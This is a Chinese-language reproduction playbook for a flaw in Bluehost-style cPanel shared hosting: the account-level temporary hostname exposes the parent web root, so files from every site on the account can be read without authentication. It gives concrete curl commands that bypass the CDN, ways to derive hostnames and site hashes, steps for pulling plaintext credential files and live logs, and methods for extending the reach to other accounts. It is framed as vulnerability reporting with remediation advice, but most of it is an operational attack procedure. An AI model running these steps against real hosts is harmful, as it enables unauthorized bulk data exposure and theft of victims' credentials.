# cPanel 账户级临时主机名父 docroot 未隔离 → 跨站文件读取（复现手册）

## 0. 结论

cPanel 类共享主机（Bluehost 系）为**每个账户**自动签发一个临时/预览主机名，形态：

```
<acct>.<region>.mybluehost.me     例：<acct>.uhd.mybluehost.me / <acct2>.uxe.mybluehost.me
```

该主机名在公网可匿名解析访问，且其 **DocumentRoot = 账户父目录 `public_html`**，而不是账户内某个站点目录。
同时 Apache 把 `public_html` 下的站点目录以 `/website_<hash>/` 前缀直出。

于是形成一条**账户维度的跨站读原语**：

```
GET /website_<任意站点hash>/<任意相对路径>   Host: <acct>.<region>.mybluehost.me
  → 读取该账户下所有站点的文件
```

它绕过各站点自身 vhost 的访问控制（每站 vhost 只暴露自己的 docroot，且可能挂了 403/重写规则；临时主机名不经过这些规则）。
当某站点把受害者明文凭据 / 活日志写在 web 根（钓鱼、仿牌、卡站 kit 的常见行为）时，这条即成为同账户全部站点的批量数据泄露入口。

实测：一个临时主机名上读到两个站点共 3,717 + 252 条**实时写入**的明文账号口令，以及 664KB 活 laravel.log。

> 与 `punit-kit-register-login-data-txt-plaintext-credential-unaut` 的区别：
> 那条是**站点自身 vhost** 文档根误配（GET `<site>/login_data.txt`）；
> 本条是**账户级临时主机名**导致的 docroot 隔离缺失，即使站点 vhost 加固、或目标站根本不是该 kit，也照样能横向读到同账户全部站点。

## 1. 前置条件

1. 目标托管在 cPanel / Bluehost 类共享主机，账户下有多个站点目录（`public_html/website_<hash>/...`）
2. 拿到该账户的临时主机名（见 §2）
3. **无需账号、无需 Cookie、无需任何认证**
4. 执行机有系统代理 / TUN 时必须 `--noproxy '*'`，自签证书加 `-k`，串行 ≥3s

## 2. 派生账户级临时主机名（三法，任一即可）

**A. AutoSSL 证书 SAN**
`crt.sh` / `certspotter` 查目标站证书，常直接列出 `<acct>.<region>.mybluehost.me`（同一张 AutoSSL 证书覆盖账户内多个站点 + 临时主机名）。

**B. 错误页绝对路径**
让站点报错（如 POST 空/畸形参数触发 500 调试页），读 `report.context.env.application_path`：

```
/homeN/<acct>/public_html/website_<hash>
```

`<acct>` 即临时主机名首段，`<hash>` 即 §3 要用的目录名。

**C. CT / DNS 旁证**
`<acct>.uhd.mybluehost.me` / `<acct>.uxe.mybluehost.me` 等区域段（uhd / uxe 等为 Bluehost 区域标识），量很小，可枚举核对。

## 3. 请求（直连源站，绕 CF/边缘）

```bash
HOST='<acct>.<region>.mybluehost.me'     # 账户级临时主机名
IP='<origin_ip>'                          # 该主机名对应源站 IP
BASE="--noproxy '*' --resolve $HOST:443:$IP"

# ① 阴性基线（必须，排除 catch-all 伪 200）
curl -sk $BASE -o /dev/null -w 'ctrl %{http_code} %{size_download}\n' \
     "https://$HOST/zz$RANDOM"
#   期望 Apache 404（实测 404 / 355B）。返回 200 且同体积 ⇒ 兜底页，结论作废。

# ② 跨 docroot 读原语确认（先读无害文件）
curl -sk $BASE -D - -o composer.json \
     "https://$HOST/website_<hash1>/composer.json"
#   期望 200 / application/json / 约 1.8KB / {"name":"laravel/laravel",...}
#   ⇒ 该 host 的 DocumentRoot 就是父 public_html，/website_<hash>/ 直通兄弟站点目录

# ③ 取目标文件（路径换成 §2B 拿到的 hash 与 kit 落盘名）
curl -sk $BASE -o login_data.txt "https://$HOST/website_<hash2>/login_data.txt"
curl -sk $BASE -o app.log        "https://$HOST/website_<hash2>/storage/logs/laravel.log"

# ④ 归属确认（这是哪一站的目录）
curl -sk $BASE "https://$HOST/website_<hash2>/"
#   看 <title> 与 <base href="https://<真实站点域名>/"> 与目标品牌对上
```

明文请求形态（无任何 Cookie）：

```
GET /website_<hash>/login_data.txt HTTP/1.1
Host: <acct>.<region>.mybluehost.me
```

## 4. 判据

| 观察 | 判定 |
|---|---|
| 随机路径 → Apache 404 / 数百字节固定页 | 基线成立（非兜底） |
| `/website_<hash>/composer.json` → 200 / application/json / ~1.8KB 起 `{"name":"laravel/laravel"` | **跨 docroot 读原语成立**（父 public_html 就是 docroot） |
| 目标文件 → 200 / `content-type: text/plain` / content-length 数十 KB~MB | 文件可读 |
| 正文出现 kit 落盘格式（如 `-------------- Fee Login -------------`、`username =:`、`Password =:`） | 明文凭据泄露（Critical 判定的核心） |
| `Last-Modified` 为分钟级 | 文件仍在**实时追加**，影响持续扩大 |
| `/website_<hash>/` → 200 且 `<base href>` 指向真实品牌域 | 目录归属确认，可写进报告 |
| `.env` / `.htaccess` → 406 / 403 | **正常**，dotfile 规则生效（见 §5），不影响上面结论 |

## 5. 能力上界（必须写进报告，别虚报）

同一临时主机名下 dotfile 仍被挡：

```
GET /website_<hash>/.env       → 406 / 226B / Mod_Security
GET /website_<hash>/.htaccess  → 403 / 358B
```

即：**拿得到站点源码/业务文件/活日志/明文凭据，拿不到 `.env` 里的 APP_KEY / DB 凭据**。
因此本条定位是「账户维度批量数据读取（Data Exposure）」，不要顺手写成「服务器失陷」或「数据库读写」。
目录列表是否可读取决于 Autoindex：`/website_<hash>/` 可能 403/404，此时按 §2B 的 `application_path` 精确拼 hash 即可。

## 6. 扩面

- **同账户多站**：同一 temphost 下换 `/website_<其它hash>/` 前缀，逐个站点取文件（一次账户维度全量）。
- **同运营方其它账户**：另一 cPanel 账户换其 temphost（区域段可能不同，如 `.uxe.` vs `.uhd.`），同一原语 100% 复现。
- **hash 来源**：`application_path`、`laravel.log`、CT SAN、兄弟站 500 页都可给出 `website_<hash>`。
- **活日志**：`/website_<hash>/storage/logs/laravel.log` 常达 MB 级，含完整请求/异常/绝对路径。

## 7. 失败时的常见原因

- **全 404**：临时主机名不对或该账户没开 AutoSSL 预览 —— 回 §2 换法派生；或源站 IP 不是这个账户。
- **随机路径也 200 且等长**：catch-all/默认站，判定 `website_<hash>` 前缀不存在，别把默认页当命中。
- **`.env` 406/403**：正常（ModSecurity / Apache dotfile 规则）。不要反复试、不要据此判整条阴性。
- **`/website_<hash>/` 403**：目录列表关闭。用 §2B 的 hash 直接拼具体文件路径，不要依赖列目录。
- **200 但正文是 HTML/极小**：Cloudflare 挑战页或站点兜底页 —— 必看 `content-type`，`text/plain` 才算。
- **走代理拿到假 200/假 404**：忘加 `--noproxy '*'`（或请求库 `trust_env=False`）。
- **凭据文件 404 但日志里有写入**：kit 变体写到 `storage/app/` 等非根路径，或文件名不同，回 500 页/日志 grep 真实路径。

## 8. 报告口径

- 类别：`info-expose`（未授权/非预期数据访问 Data Exposure）
- 定性：账户级访问控制缺失 → 跨站点批量读取；若含实时明文凭据、可用性/机密性全失时按 High~Critical 评估（本条 finding 定 high）
- 证据必含：404 基线、`composer.json` 200（证明 docroot 是父 public_html）、目标文件响应头（状态码/content-type/content-length/last-modified）、归属页 `<base href>`、`.env` 被挡的对照（界定能力上界）
- 统计只给聚合数字 + 掩码样本；原文只留取证目录
- 整改：共享主机侧对账户临时主机名关闭匿名访问（或为每个站点建独立子目录 docroot 并禁止 `/website_*` 父级直出）；站点侧停止明文落盘并把凭据文件移出 web 根